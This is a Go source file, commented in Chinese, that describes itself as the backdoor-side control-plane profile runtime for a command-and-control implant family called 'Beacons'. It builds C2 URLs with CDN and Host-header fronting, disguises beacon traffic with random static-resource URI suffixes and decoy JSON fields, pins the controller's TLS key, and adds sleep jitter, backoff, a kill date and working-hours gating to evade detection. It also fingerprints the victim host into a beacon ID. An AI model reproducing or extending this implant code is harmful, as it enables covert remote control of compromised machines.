// Package profile 是后门侧的控制面 profile 运行时。
//
// 本文件在四棵 Beacons 模板树中逐字节一致（parity 测试守护），
// 由 builder 生成的 config.PROFILE 提供具体取值。
package profile

import (
	"crypto/sha256"
	"crypto/tls"
	"crypto/x509"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"math/rand"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/user"
	"runtime"
	"sort"
	"strings"
	"time"
)

// Profile 是 builder 写入 config/conf.go 的控制面配置。
type Profile struct {
	Name                   string
	MountPrefix            string
	Method                 string
	UserAgent              string
	ContentType            string
	Headers                map[string]string
	TimeoutSeconds         int
	HostHeader             string
	ProxyMode              string
	ProxyURL               string
	RequestUserField       string
	RequestDataField       string
	ResponseUserField      string
	ResponseDataField      string
	MsgField               string
	StatusField            string
	Encoding               string
	PaddingMaxBytes        int
	ResponseHeaders        map[string]string
	StatusOK               int
	StatusError            int
	StatusInvalidSession   int
	TLSEnabled             bool
	TLSServerName          string
	TLSPinSHA256           string
	CryptoIDHeader         string
	CryptoHandshakeHeader  string
	TimestampSkewSeconds   int
	SleepSeconds           int
	JitterPercent          int
	MaxRetry               int
	RetryBackoffSeconds    int
	RetryBackoffMaxSeconds int
	KillUnix               int64
	WorkStartMin           int
	WorkEndMin             int
	WorkDaysMask           int
	OutOfHoursSleepSeconds int

	// RequestExtraFields 是请求体伪装字段：合成进请求 JSON，编译期固化。
	// 监听器按字段名解析既有信封字段，忽略这些伪装字段。
	RequestExtraFields map[string]string

	// 路由形状：每条控制面路由各自的 URI 后缀池。
	// 后门每次请求随机选一个后缀追加在路由值之后，流量外形像取静态资源；
	// 监听器对每条路由同时挂载精确路径与通配后缀，存量无后缀载荷照常命中。
	AliveSuffixes     []string
	HeartbeatSuffixes []string
	ResultSuffixes    []string
	ProcessSuffixes   []string
	FileDirSuffixes   []string

	// HeartbeatMethodGET 为真时心跳改用 GET，上行密封数据放 query 参数。
	// 编码后超过 MaxGetQueryLength 字节时自动回落 POST。
	HeartbeatMethodGET bool
	// HeartbeatQueryField 是心跳 GET 形态下承载上行数据的 query 参数名。
	HeartbeatQueryField string
}

// MaxGetQueryLength 是 GET 形态心跳上行数据的字节上限（编码后长度）；超过即回落 POST。
const MaxGetQueryLength = 1500

// DefaultQueryField 是心跳 GET 形态下 query 参数的缺省名。
const DefaultQueryField = "q"

// MountPath 返回控制面挂载前缀；根路径返回空串。
func (p Profile) MountPath() string {
	if p.MountPrefix == "/" {
		return ""
	}
	return p.MountPrefix
}

// URL 拼出控制面完整 URL。yun 非空时走 CDN（https），否则按 TLSEnabled 选 scheme。
func (p Profile) URL(server, port, yun, route string) string {
	if !strings.HasPrefix(route, "/") {
		route = "/" + route
	}
	path := p.MountPath() + route
	if yun != "" {
		y := strings.TrimSpace(strings.TrimSuffix(yun, "/"))
		if i := strings.Index(y, "://"); i >= 0 {
			y = y[i+3:]
		}
		return "https://" + y + path
	}
	scheme := "http"
	if p.TLSEnabled {
		scheme = "https"
	}
	host := strings.TrimSpace(server)
	host = strings.TrimPrefix(host, "[")
	host = strings.TrimSuffix(host, "]")
	if port != "" {
		host = net.JoinHostPort(host, port)
	} else if strings.Contains(host, ":") {
		host = "[" + host + "]"
	}
	return scheme + "://" + host + path
}

// URLWithSuffix 在控制面 URL 后追加一个随机后缀；后缀池为空时原样返回。
//
// 每次请求独立选取，使同一路由的多次请求在流量上呈现不同的资源路径。
func (p Profile) URLWithSuffix(server, port, yun, route string, suffixes []string) string {
	base := p.URL(server, port, yun, route)
	suffix := p.PickSuffix(suffixes)
	if suffix == "" {
		return base
	}
	return base + "/" + suffix
}

// PickSuffix 从后缀池随机取一个；池为空返回空串。
func (p Profile) PickSuffix(suffixes []string) string {
	if len(suffixes) == 0 {
		return ""
	}
	return suffixes[rand.Intn(len(suffixes))]
}

// URLWithQuery 在 URL 上追加一个 query 参数。
func (p Profile) URLWithQuery(base, name, value string) string {
	sep := "?"
	if strings.Contains(base, "?") {
		sep = "&"
	}
	return base + sep + url.QueryEscape(name) + "=" + url.QueryEscape(value)
}

// Client 构造控制面 HTTP 客户端（超时、代理、TLS pin）。
// yun 非空时使用系统根证书验证 CDN 证书，不校验监听器 pin。
func (p Profile) Client(yun string) *http.Client {
	transport := &http.Transport{Proxy: p.proxyFunc()}
	if p.TLSEnabled || yun != "" {
		cfg := &tls.Config{MinVersion: tls.VersionTLS12}
		if p.TLSServerName != "" {
			cfg.ServerName = p.TLSServerName
		}
		if yun == "" && p.TLSPinSHA256 != "" {
			pin := p.TLSPinSHA256
			cfg.InsecureSkipVerify = true
			cfg.VerifyPeerCertificate = func(rawCerts [][]byte, _ [][]*x509.Certificate) error {
				if len(rawCerts) == 0 {
					return fmt.Errorf("服务端未提供证书")
				}
				cert, err := x509.ParseCertificate(rawCerts[0])
				if err != nil {
					return err
				}
				sum := sha256.Sum256(cert.RawSubjectPublicKeyInfo)
				want, err := hex.DecodeString(pin)
				if err != nil || len(want) != len(sum) {
					return fmt.Errorf("pin 格式非法")
				}
				diff := byte(0)
				for i := range sum {
					diff |= sum[i] ^ want[i]
				}
				if diff != 0 {
					return fmt.Errorf("证书 SPKI pin 不匹配")
				}
				return nil
			}
		}
		transport.TLSClientConfig = cfg
	}
	timeout := time.Duration(p.TimeoutSeconds) * time.Second
	if timeout <= 0 {
		timeout = 30 * time.Second
	}
	return &http.Client{Transport: transport, Timeout: timeout}
}

// ProxyFunc 返回当前代理策略，供 fileworker WebSocket dialer 复用。
func (p Profile) ProxyFunc() func(*http.Request) (*url.URL, error) { return p.proxyFunc() }

func (p Profile) proxyFunc() func(*http.Request) (*url.URL, error) {
	switch strings.ToLower(p.ProxyMode) {
	case "system":
		return http.ProxyFromEnvironment
	case "manual":
		u, err := url.Parse(p.ProxyURL)
		if err != nil {
			return nil
		}
		return http.ProxyURL(u)
	default:
		return nil
	}
}

// ApplyHeaders 设置 UA、Content-Type、静态请求头与 Host Header。
func (p Profile) ApplyHeaders(req *http.Request) {
	if p.UserAgent != "" {
		req.Header.Set("User-Agent", p.UserAgent)
	}
	if p.ContentType != "" && req.Body != nil {
		req.Header.Set("Content-Type", p.ContentType)
	}
	for k, v := range p.Headers {
		req.Header.Set(k, v)
	}
	if p.HostHeader != "" {
		req.Host = p.HostHeader
	}
}

// Encode 按 profile 编码输出。
func (p Profile) Encode(data []byte) string {
	switch p.Encoding {
	case "hex":
		return hex.EncodeToString(data)
	case "base64url":
		return base64.RawURLEncoding.EncodeToString(data)
	default:
		return base64.StdEncoding.EncodeToString(data)
	}
}

// Decode 解析 profile 编码。
func (p Profile) Decode(s string) ([]byte, error) {
	switch p.Encoding {
	case "hex":
		return hex.DecodeString(s)
	case "base64url":
		return base64.RawURLEncoding.DecodeString(s)
	default:
		return base64.StdEncoding.DecodeString(s)
	}
}

// SleepDelay 返回本次心跳间隔：基础 sleep + 0..sleep*jitter% 的随机量。
func (p Profile) SleepDelay() int {
	return p.SleepDelayBase(p.SleepSeconds)
}

// SleepDelayBase 使用运行时基础 sleep（0x002 可改）计算本次间隔。
func (p Profile) SleepDelayBase(base int) int {
	if base < 1 {
		base = 1
	}
	if p.JitterPercent <= 0 {
		return base
	}
	maxJitter := base * p.JitterPercent / 100
	if maxJitter <= 0 {
		return base
	}
	return base + rand.Intn(maxJitter+1)
}

// Backoff 返回第 failures 次连续失败后的等待秒数（指数退避，封顶）。
func (p Profile) Backoff(failures int) int {
	base := p.RetryBackoffSeconds
	if base < 1 {
		base = 1
	}
	max := p.RetryBackoffMaxSeconds
	if max < base {
		max = base
	}
	delay := base
	for i := 1; i < failures && delay < max; i++ {
		delay *= 2
	}
	if delay > max {
		delay = max
	}
	return delay
}

// KillDateReached 判断是否已过 kill date。
func (p Profile) KillDateReached(now time.Time) bool {
	return p.KillUnix > 0 && now.Unix() >= p.KillUnix
}

// InWorkingHours 判断当前本地时间是否在工作窗口内。
func (p Profile) InWorkingHours(now time.Time) bool {
	if p.WorkDaysMask == 0 && p.WorkStartMin == 0 && p.WorkEndMin == 0 {
		return true
	}
	if p.WorkDaysMask != 0 && p.WorkDaysMask&(1<<uint(int(now.Weekday()))) == 0 {
		return false
	}
	minute := now.Hour()*60 + now.Minute()
	if p.WorkStartMin == p.WorkEndMin {
		return true
	}
	if p.WorkStartMin < p.WorkEndMin {
		return minute >= p.WorkStartMin && minute < p.WorkEndMin
	}
	return minute >= p.WorkStartMin || minute < p.WorkEndMin
}

// BeaconID 由 salt 与主机指纹派生稳定 32 位十六进制 ID。
func (p Profile) BeaconID(salt string) string {
	hostname, _ := os.Hostname()
	username := ""
	if u, err := user.Current(); err == nil && u != nil {
		username = u.Username
	}
	macs := make([]string, 0, 4)
	if ifaces, err := net.Interfaces(); err == nil {
		for _, iface := range ifaces {
			if mac := iface.HardwareAddr.String(); mac != "" {
				macs = append(macs, mac)
			}
		}
	}
	sort.Strings(macs)
	material := strings.Join([]string{
		salt, hostname, username, runtime.GOOS, runtime.GOARCH, strings.Join(macs, ","),
	}, "|")
	sum := sha256.Sum256([]byte(material))
	return hex.EncodeToString(sum[:16])
}
